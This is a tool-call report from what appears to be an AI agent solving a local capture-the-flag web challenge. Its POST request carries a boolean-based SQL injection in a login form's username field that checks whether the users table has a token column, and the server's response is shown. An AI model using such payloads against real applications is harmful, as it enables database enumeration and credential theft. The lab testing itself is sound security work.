# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-9f86296625ae551bb2298f01
- **Identifier**: col_token

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    password: x12345678
    submit: submit
    username: admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='token')=1 -- -
fuzztag: false
https: auto
max-body-size: 128
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: 495440e6-3ffc-42d9-b531-318868ab7dd2
timeout: 10
url: http://127.0.0.1:32938/index.php
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 23,
  "duration_ms": 7,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:32938/index.php
[info] request packet (468 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32938
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 218

password=x12345678&submit=submit&username=admin%27+AND+%28SELECT+COUNT%28%2A%29+FROM+information_schema.columns+WHERE+table_schema%3DDATABASE%28%29+AND+table_name%3D%27users%27+AND+column_name%3D%27token%27%29%3D1+--+-
[info] response: HTTP/1.1 200 OK (body size: 23)
[info] response packet (339 bytes):
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 04:20:56 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=fkaf988fsg4fag070hf09tmhd8; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=utf-8
Content-Length: 23

{"response":"username"}


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/9_session_20261201_49544/task_react-http12700132938this_challenge_-3Mr8gcvW/tool_calls/116_do_http_request_col_token/manifest.json)
